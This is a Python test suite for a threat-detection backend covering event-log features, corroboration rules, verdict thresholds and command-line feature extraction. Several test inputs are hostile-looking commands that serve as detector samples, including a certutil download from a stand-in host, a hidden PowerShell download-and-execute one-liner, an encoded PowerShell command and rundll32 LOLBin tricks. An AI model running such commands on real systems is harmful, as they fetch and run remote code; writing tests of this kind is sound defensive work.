"""Feature derivation, corroboration policy, thresholds and cmdline features."""
from __future__ import annotations

import math
import sys
import unittest
from pathlib import Path

TEST_DIR = Path(__file__).resolve().parent
if str(TEST_DIR) not in sys.path:
    sys.path.insert(0, str(TEST_DIR))

from support import BACKEND_ROOT, FAMILIES, MODEL_FEATURES, SIGNALS, eventlog_payload

from context import finalize_eventlog_score
from features import (
    CMD_FEATURE_NAMES,
    THRESHOLD_RECORD,
    assess_case,
    behaviour_evidence,
    calculate_entropy,
    cmdline_features,
    derive_model_features,
    eventlog_corroboration,
    eventlog_flags,
    looks_like_derived_vector,
    normalize_eventlog_payload,
    normalize_label_series,
    tokenize,
    verdict_for,
)


class ThresholdTests(unittest.TestCase):
    def test_threshold_record_is_frozen_at_audited_values(self):
        self.assertEqual(THRESHOLD_RECORD, {"malicious": 80.0, "suspicious": 65.0, "medium": 55.0})

    def test_verdict_boundaries(self):
        cases = [
            (0.0, "BENIGN", "LOW"),
            (54.99, "BENIGN", "LOW"),
            (55.0, "SUSPICIOUS", "MEDIUM"),
            (64.99, "SUSPICIOUS", "MEDIUM"),
            (65.0, "SUSPICIOUS", "HIGH"),
            (79.99, "SUSPICIOUS", "HIGH"),
            (80.0, "MALICIOUS", "CRITICAL"),
            (100.0, "MALICIOUS", "CRITICAL"),
        ]
        for score, verdict, level in cases:
            with self.subTest(score=score):
                self.assertEqual(verdict_for(score), (verdict, level))


class FeatureDerivationTests(unittest.TestCase):
    def setUp(self):
        self.payload = {
            "total_events": 100,
            "window_minutes": 10,
            "family_totals": {
                "auth": 50,
                "process": 20,
                "account": 10,
                "persistence": 5,
                "scripting": 10,
                "lateral": 3,
                "antiforensics": 2,
            },
            "signals": {"injection": 4, "process_access": 2, "script_block": 8},
            "baseline_total_events": 50,
            "baseline_minutes": 10,
            "baseline_family_totals": {
                "auth": 30,
                "process": 10,
                "account": 2,
                "persistence": 2,
                "scripting": 3,
                "lateral": 2,
                "antiforensics": 1,
            },
            "baseline_signals": {"process_access": 1, "script_block": 1},
        }

    def test_feature_names_match_ordered_contract(self):
        derived = derive_model_features(self.payload)
        self.assertEqual(list(derived), MODEL_FEATURES)
        self.assertEqual(len(derived), 26)
        self.assertTrue(all(isinstance(value, float) and math.isfinite(value) for value in derived.values()))

    def test_exact_formula_with_baseline(self):
        derived = derive_model_features(self.payload)
        self.assertAlmostEqual(derived["auth_share"], 0.5)
        self.assertAlmostEqual(derived["process_share"], 0.2)
        self.assertAlmostEqual(derived["scripting_share"], 0.1)
        self.assertAlmostEqual(derived["antiforensics_share"], 0.02)
        self.assertAlmostEqual(derived["log_events_per_minute"], math.log1p(10.0))
        self.assertAlmostEqual(derived["injection_share"], 0.04)
        self.assertAlmostEqual(derived["process_access_share"], 0.02)
        self.assertAlmostEqual(derived["script_block_share"], 0.08)
        self.assertAlmostEqual(derived["log_signal_per_minute"], math.log1p(1.4))
        self.assertEqual(derived["baseline_available"], 1.0)
        self.assertAlmostEqual(derived["log_baseline_events_per_minute"], math.log1p(5.0))
        self.assertAlmostEqual(derived["rate_log_ratio"], math.log(10.1 / 5.1))
        self.assertAlmostEqual(derived["auth_delta"], 0.5 - 0.6)
        self.assertAlmostEqual(derived["process_delta"], 0.2 - 0.2)
        self.assertAlmostEqual(derived["scripting_delta"], 0.1 - 0.06)
        self.assertAlmostEqual(derived["antiforensics_delta"], 0.02 - 0.02)
        self.assertAlmostEqual(derived["signal_rate_log_ratio"], math.log(1.41 / 0.21))

    def test_no_baseline_zeroes_ratios_and_deltas(self):
        payload = eventlog_payload(baseline_total_events=0.0)
        derived = derive_model_features(payload)
        self.assertEqual(derived["baseline_available"], 0.0)
        self.assertEqual(derived["rate_log_ratio"], 0.0)
        self.assertEqual(derived["signal_rate_log_ratio"], 0.0)
        for family in ("auth", "process", "scripting", "antiforensics"):
            self.assertEqual(derived[f"{family}_delta"], 0.0)

    def test_derived_vector_detection(self):
        self.assertTrue(looks_like_derived_vector({"auth_share": 1.0}))
        self.assertTrue(looks_like_derived_vector({"x_share": 1.0, "y_delta": 0.0, "z_share": 0.2}))
        self.assertFalse(looks_like_derived_vector({"auth": 3, "process": 4}))
        self.assertFalse(looks_like_derived_vector(None))
        self.assertFalse(looks_like_derived_vector({}))


class NormalizePayloadTests(unittest.TestCase):
    def test_missing_window_minutes_is_warned_and_normalized_to_one(self):
        normalized, warnings, direct = normalize_eventlog_payload(
            {"family_totals": {"auth": 5, "process": 5}, "signals": {}, "total_events": 10}
        )
        self.assertIsNone(direct)
        self.assertEqual(normalized["window_minutes"], 1.0)
        self.assertTrue(any("window_minutes is missing" in text for text in warnings))

    def test_non_positive_window_minutes_is_warned(self):
        normalized, warnings, _ = normalize_eventlog_payload(
            {"family_totals": {}, "signals": {}, "total_events": 0, "window_minutes": 0}
        )
        self.assertEqual(normalized["window_minutes"], 1.0)
        self.assertTrue(any("not positive" in text for text in warnings))
        self.assertTrue(any("No event family counts" in text for text in warnings))
        self.assertTrue(any("total_events is missing or zero" in text for text in warnings))

    def test_baseline_total_without_breakdown_is_discarded_honestly(self):
        normalized, warnings, _ = normalize_eventlog_payload(
            {
                "total_events": 20,
                "window_minutes": 5,
                "family_totals": {"auth": 20},
                "signals": {},
                "baseline_total_events": 15,
                "baseline_minutes": 5,
            }
        )
        self.assertEqual(normalized["baseline_total_events"], 0.0)
        self.assertTrue(any("without baseline family counts" in text for text in warnings))
        derived = derive_model_features(normalized)
        self.assertEqual(derived["baseline_available"], 0.0)

    def test_flat_baseline_columns_are_supported(self):
        payload = {
            "total_events": 20,
            "window_minutes": 5,
            "family_totals": {"auth": 20},
            "signals": {"injection": 2},
            "baseline_total_events": 10,
            "baseline_minutes": 5,
            "baseline_auth": 10,
            "baseline_process": 0,
            "baseline_injection": 1,
        }
        normalized, warnings, _ = normalize_eventlog_payload(payload)
        self.assertEqual(normalized["baseline_total_events"], 10.0)
        self.assertEqual(normalized["baseline_family_totals"]["auth"], 10.0)
        self.assertEqual(normalized["baseline_signals"]["injection"], 1.0)
        self.assertFalse(any("without baseline family counts" in text for text in warnings))

    def test_direct_derived_vector_is_preserved(self):
        vector = derive_model_features(eventlog_payload())
        payload = {
            "total_events": 240,
            "window_minutes": 10,
            "signals": {"injection": 3},
            "raw_features": {"auth": 80, "process": 50},
            "features": vector,
        }
        normalized, warnings, direct = normalize_eventlog_payload(payload)
        self.assertEqual(warnings, [])
        self.assertIsNotNone(direct)
        self.assertEqual(set(direct or {}), set(MODEL_FEATURES))
        self.assertEqual(normalized["family_totals"]["auth"], 80.0)
        self.assertEqual(normalized["signals"], {"injection": 3})


class CorroborationPolicyTests(unittest.TestCase):
    def test_weak_signals_alone_do_not_corroborate(self):
        payload = eventlog_payload(
            total_events=100,
            baseline_total_events=100,
            signal_overrides={"process_access": 5, "service_install": 2, "task_register": 1},
            baseline_signal_overrides={},
        )
        corroborated, reasons = eventlog_corroboration(payload)
        self.assertFalse(corroborated)
        self.assertEqual(reasons, [])

    def test_strong_artefacts_corroborate(self):
        cases = [
            ({"injection": 1}, "Sysmon injection events=1"),
            ({"log_clear": 2}, "audit log cleared events=2"),
            ({"defender": 3}, "Defender detection/config events=3"),
        ]
        for overrides, expected in cases:
            with self.subTest(overrides=overrides):
                payload = eventlog_payload(
                    total_events=100,
                    baseline_total_events=100,
                    signal_overrides=overrides,
                    baseline_signal_overrides={},
                )
                corroborated, reasons = eventlog_corroboration(payload)
                self.assertTrue(corroborated)
                self.assertIn(expected, reasons)

    def test_dense_script_blocks_corroborate(self):
        dense = eventlog_payload(
            total_events=100,
            window_minutes=10,
            baseline_total_events=100,
            signal_overrides={"script_block": 10},
            baseline_signal_overrides={},
        )
        corroborated, reasons = eventlog_corroboration(dense)
        self.assertTrue(corroborated)
        self.assertIn("PowerShell script blocks=10 (1.0/min)", reasons)

        sparse = eventlog_payload(
            total_events=100,
            window_minutes=10,
            baseline_total_events=100,
            signal_overrides={"script_block": 9},
            baseline_signal_overrides={},
        )
        self.assertFalse(eventlog_corroboration(sparse)[0])

    def test_rate_spike_corroborates(self):
        payload = eventlog_payload(
            total_events=400,
            window_minutes=10,
            baseline_total_events=100,
            baseline_minutes=10,
            signal_overrides={},
            baseline_signal_overrides={},
        )
        corroborated, reasons = eventlog_corroboration(payload)
        self.assertTrue(corroborated)
        self.assertTrue(any("x baseline" in reason for reason in reasons), reasons)

    def test_eventlog_flags_severity_and_spike(self):
        payload = eventlog_payload(
            total_events=400,
            window_minutes=10,
            baseline_total_events=100,
            baseline_minutes=10,
            signal_overrides={
                "injection": 2,
                "log_clear": 1,
                "defender": 0,
                "defender_config": 1,
                "script_block": 12,
                "process_access": 3,
            },
            baseline_signal_overrides={},
        )
        flags = eventlog_flags(payload)
        by_label = {flag["label"]: flag for flag in flags}
        self.assertEqual(by_label["Sysmon process injection (8/10/25)"]["severity"], "strong")
        self.assertEqual(by_label["Sysmon process injection (8/10/25)"]["count"], 2)
        self.assertEqual(by_label["audit log cleared (1102/104)"]["severity"], "strong")
        self.assertEqual(by_label["PowerShell script block logging (4103/4104)"]["severity"], "strong")
        self.assertEqual(by_label["Defender configuration change (5001/5007/5010)"]["severity"], "weak")
        self.assertEqual(by_label["Sysmon process access (10)"]["severity"], "weak")
        self.assertEqual(by_label["event-rate spike"]["severity"], "strong")
        self.assertNotIn("Defender detection (1116-1119)", by_label)

    def test_uncorroborated_high_score_is_downgraded(self):
        payload = eventlog_payload(
            total_events=100,
            baseline_total_events=100,
            signal_overrides={"process_access": 1},
            baseline_signal_overrides={},
        )
        result = finalize_eventlog_score(
            0.97,
            payload,
            MODEL_FEATURES,
            source_vector={},
            derived=derive_model_features(payload),
            use_direct=False,
            warnings=[],
            capture="benign-busy",
        )
        self.assertEqual(result["verdict"], "SUSPICIOUS")
        self.assertEqual(result["threat_level"], "HIGH")
        self.assertFalse(result["corroborated"])
        self.assertIsNotNone(result["policy_adjustment"])
        self.assertEqual(result["reasons"]["raw_verdict"], "MALICIOUS")
        self.assertEqual(result["risk"], 97.0)

    def test_corroborated_high_score_stays_malicious(self):
        payload = eventlog_payload(
            total_events=100,
            baseline_total_events=100,
            signal_overrides={"injection": 1},
            baseline_signal_overrides={},
        )
        result = finalize_eventlog_score(
            0.97,
            payload,
            MODEL_FEATURES,
            source_vector={},
            derived=derive_model_features(payload),
            use_direct=False,
            warnings=[],
            capture="injected",
        )
        self.assertEqual(result["verdict"], "MALICIOUS")
        self.assertEqual(result["threat_level"], "CRITICAL")
        self.assertTrue(result["corroborated"])
        self.assertIsNone(result["policy_adjustment"])

    def test_threshold_boundary_below_80_is_suspicious(self):
        payload = eventlog_payload()
        result = finalize_eventlog_score(
            0.80,
            payload,
            MODEL_FEATURES,
            source_vector={},
            derived=derive_model_features(payload),
            use_direct=False,
            warnings=[],
            capture="boundary",
        )
        self.assertEqual(result["risk"], 80.0)
        self.assertEqual(result["verdict"], "SUSPICIOUS")  # downgraded: no corroboration
        result_79 = finalize_eventlog_score(
            0.7999,
            payload,
            MODEL_FEATURES,
            source_vector={},
            derived=derive_model_features(payload),
            use_direct=False,
            warnings=[],
            capture="below",
        )
        self.assertEqual(result_79["verdict"], "SUSPICIOUS")
        self.assertEqual(result_79["threat_level"], "HIGH")


class AssessCaseTests(unittest.TestCase):
    def test_no_available_engines(self):
        outcome = assess_case(
            {
                "eventlog": {"available": False, "verdict": "BENIGN"},
                "memory": {"available": False, "verdict": None},
            }
        )
        self.assertIsNone(outcome["verdict"])
        self.assertIsNone(outcome["threat_level"])
        self.assertIn("No evidence source", outcome["reason"])

    def test_corroborated_malicious_wins(self):
        outcome = assess_case(
            {
                "eventlog": {
                    "verdict": "MALICIOUS",
                    "corroborated": True,
                    "corroboration_reasons": ["Sysmon injection events=1"],
                },
                "memory": {"verdict": "BENIGN"},
            }
        )
        self.assertEqual(outcome["verdict"], "MALICIOUS")
        self.assertEqual(outcome["threat_level"], "CRITICAL")
        self.assertIn("eventlog", outcome["reason"])

    def test_uncorroborated_malicious_is_suspicious(self):
        outcome = assess_case(
            {
                "eventlog": {"verdict": "MALICIOUS", "corroborated": False},
                "memory": {"verdict": "BENIGN"},
            }
        )
        self.assertEqual(outcome["verdict"], "SUSPICIOUS")
        self.assertEqual(outcome["threat_level"], "HIGH")

    def test_two_suspicious_engines_combine(self):
        outcome = assess_case(
            {
                "eventlog": {"verdict": "SUSPICIOUS"},
                "cmdline": {"verdict": "SUSPICIOUS"},
            }
        )
        self.assertEqual(outcome["verdict"], "SUSPICIOUS")
        self.assertEqual(outcome["threat_level"], "HIGH")

    def test_one_suspicious_engine_is_benign(self):
        outcome = assess_case(
            {
                "eventlog": {"verdict": "SUSPICIOUS"},
                "cmdline": {"verdict": "BENIGN"},
                "memory": {"available": False, "verdict": "MALICIOUS", "corroborated": True},
            }
        )
        self.assertEqual(outcome["verdict"], "BENIGN")
        self.assertEqual(outcome["threat_level"], "LOW")


class CmdlineFeatureTests(unittest.TestCase):
    def test_empty_command_is_all_zero(self):
        values = cmdline_features("")
        self.assertEqual(list(values), CMD_FEATURE_NAMES)
        self.assertTrue(all(value == 0.0 for value in values.values()))

    def test_encoded_command_detection(self):
        command = (
            "powershell.exe -NoProfile -enc "
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="
        )
        values = cmdline_features(command)
        self.assertEqual(values["has_b64"], 1.0)
        self.assertEqual(values["arg_count"], 4.0)
        self.assertEqual(values["is_system32_binary"], 0.0)
        self.assertEqual(values["references_user_writable_dir"], 0.0)
        self.assertGreater(values["token_hits"], 0.0)
        self.assertGreater(values["length"], 0.0)
        self.assertGreater(values["entropy"], 0.0)
        self.assertGreater(values["upper_ratio"], 0.0)
        self.assertLessEqual(values["upper_ratio"], 1.0)
        self.assertLessEqual(values["special_ratio"], 1.0)

    def test_command_behaviour_and_paths(self):
        command = (
            'C:\\Windows\\System32\\rundll32.exe C:\\Users\\analyst\\Desktop\\evil.ps1 '
            'javascript:alert(1) "-w hidden"'
        )
        values = cmdline_features(command)
        self.assertEqual(values["is_system32_binary"], 1.0)
        self.assertEqual(values["references_user_writable_dir"], 1.0)
        self.assertEqual(values["has_script_extension_arg"], 1.0)
        self.assertGreaterEqual(values["token_hits"], 3.0)
        evidence = behaviour_evidence(tokenize(command))
        self.assertIn("lolbin", evidence)
        self.assertIn("script-uri", evidence)
        self.assertIn("hidden-or-bypass-flag", evidence)

    def test_arguments_inside_flags_are_not_encoded_evidence(self):
        command = (
            "chrome.exe --gpu-preferences="
            "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        )
        values = cmdline_features(command)
        self.assertEqual(values["has_b64"], 0.0)
        self.assertEqual(values["token_hits"], 0.0)

    def test_lookalike_file_names_do_not_trigger_hidden_flag(self):
        self.assertEqual(behaviour_evidence(["notepad.exe", "C:\\Users\\a\\Hidden.kdbx"]), [])

    def test_entropy(self):
        self.assertEqual(calculate_entropy(""), 0.0)
        self.assertEqual(calculate_entropy("aaaa"), 0.0)
        self.assertAlmostEqual(calculate_entropy("ab"), 1.0)

    def test_label_normalization(self):
        self.assertEqual(normalize_label_series(["1", "malicious", "True", "attack", "malware", 1]), [1] * 6)
        self.assertEqual(normalize_label_series(["0", "benign", "false", "normal", "clean", 0]), [0] * 6)
        self.assertEqual(normalize_label_series([1.0, 0.0, "1.0", "0.0"]), [1, 0, 1, 0])
        for bad in (["2"], ["abc"], [""], ["-1"], ["yes"]):
            with self.subTest(bad=bad):
                with self.assertRaises(ValueError):
                    normalize_label_series(bad)


class BackendParityTests(unittest.TestCase):
    """Keep the self-contained sidecar copies aligned with the project backend."""

    @classmethod
    def setUpClass(cls):
        if not BACKEND_ROOT.is_dir():
            raise unittest.SkipTest("backend directory is absent; parity checks skipped")
        backend_string = str(BACKEND_ROOT)
        if backend_string not in sys.path:
            sys.path.insert(0, backend_string)
        try:
            from app.engines import cmdline_engine, policy
            from app.parsers import eventlog_features
        except Exception as error:  # noqa: BLE001 - optional dependency e.g. pandas/xgboost
            raise unittest.SkipTest(f"backend modules unavailable for parity: {error}") from error
        cls.backend_features = eventlog_features
        cls.backend_policy = policy
        cls.backend_cmdline = cmdline_engine.CommandLineEngine

    def test_derived_eventlog_features_match_backend(self):
        payloads = [
            eventlog_payload(),
            eventlog_payload(total_events=0, window_minutes=0, baseline_total_events=0),
            {
                "total_events": 30,
                "window_minutes": 5,
                "family_totals": {"auth": 30},
                "signals": {"injection": 2, "log_clear": 1},
                "baseline_total_events": 20,
                "baseline_minutes": 5,
                "baseline_family_totals": {"auth": 20},
                "baseline_signals": {"injection": 1},
            },
        ]
        for payload in payloads:
            with self.subTest(total=payload.get("total_events")):
                ours = derive_model_features(payload)
                theirs = self.backend_features.derive_model_features(payload)
                self.assertEqual(list(ours), list(theirs))
                for name in ours:
                    self.assertAlmostEqual(ours[name], theirs[name], places=10, msg=name)

    def test_eventlog_corroboration_matches_backend(self):
        payloads = [
            eventlog_payload(),
            eventlog_payload(signal_overrides={"injection": 1}, baseline_signal_overrides={}),
            eventlog_payload(signal_overrides={"log_clear": 1}, baseline_signal_overrides={}),
            eventlog_payload(signal_overrides={"defender": 1}, baseline_signal_overrides={}),
            eventlog_payload(
                total_events=100,
                window_minutes=10,
                baseline_total_events=100,
                signal_overrides={"script_block": 10},
                baseline_signal_overrides={},
            ),
            eventlog_payload(
                total_events=400,
                window_minutes=10,
                baseline_total_events=100,
                baseline_minutes=10,
                signal_overrides={},
                baseline_signal_overrides={},
            ),
        ]
        for payload in payloads:
            with self.subTest(signals=payload["signals"]):
                ours = eventlog_corroboration(payload)
                theirs = self.backend_policy.eventlog_corroboration(payload)
                self.assertEqual(ours[0], theirs[0])
                self.assertEqual(ours[1], theirs[1])

    def test_assess_case_matches_backend_verdicts(self):
        scenarios = [
            {"eventlog": {"verdict": "BENIGN"}, "memory": {"verdict": "BENIGN"}},
            {"eventlog": {"verdict": "SUSPICIOUS"}},
            {"eventlog": {"verdict": "SUSPICIOUS"}, "cmdline": {"verdict": "SUSPICIOUS"}},
            {
                "eventlog": {
                    "verdict": "MALICIOUS",
                    "corroborated": True,
                    "corroboration_reasons": ["Sysmon injection events=1"],
                },
                "memory": {"verdict": "BENIGN"},
            },
            {"eventlog": {"verdict": "MALICIOUS", "corroborated": False}},
        ]
        for engines in scenarios:
            with self.subTest(engines=engines):
                ours = assess_case(engines)
                theirs = self.backend_policy.assess_case(engines)
                self.assertEqual(ours["verdict"], theirs["verdict"])
                self.assertEqual(ours["threat_level"], theirs["threat_level"])
                if ours["verdict"] == "MALICIOUS":
                    self.assertEqual(ours["reason"], theirs["reason"])

    def test_cmdline_features_match_backend(self):
        commands = [
            "",
            "notepad.exe C:\\Windows\\System32\\drivers\\etc\\hosts",
            (
                "powershell.exe -NoProfile -enc "
                "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="
            ),
            (
                "powershell.exe -NoProfile -EncodedCommand "
                "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="
            ),
            "certutil.exe -urlcache -split -f http://example.invalid/a.exe C:\\Users\\Public\\a.exe",            "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
            "cmd.exe /c powershell -w hidden -nop -c iex (New-Object Net.WebClient).DownloadString('http://x')",
            (
                "chrome.exe --gpu-preferences="
                "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
            ),
        ]
        backend = self.backend_cmdline
        for command in commands:
            with self.subTest(command=command[:40]):
                ours = cmdline_features(command)
                frame = backend.extract_features(command)
                theirs = {
                    name: float(frame.iloc[0][name])
                    for name in backend.FEATURE_NAMES
                }
                self.assertEqual(list(ours), list(theirs))
                for name in ours:
                    self.assertAlmostEqual(ours[name], theirs[name], places=10, msg=name)


if __name__ == "__main__":
    unittest.main()
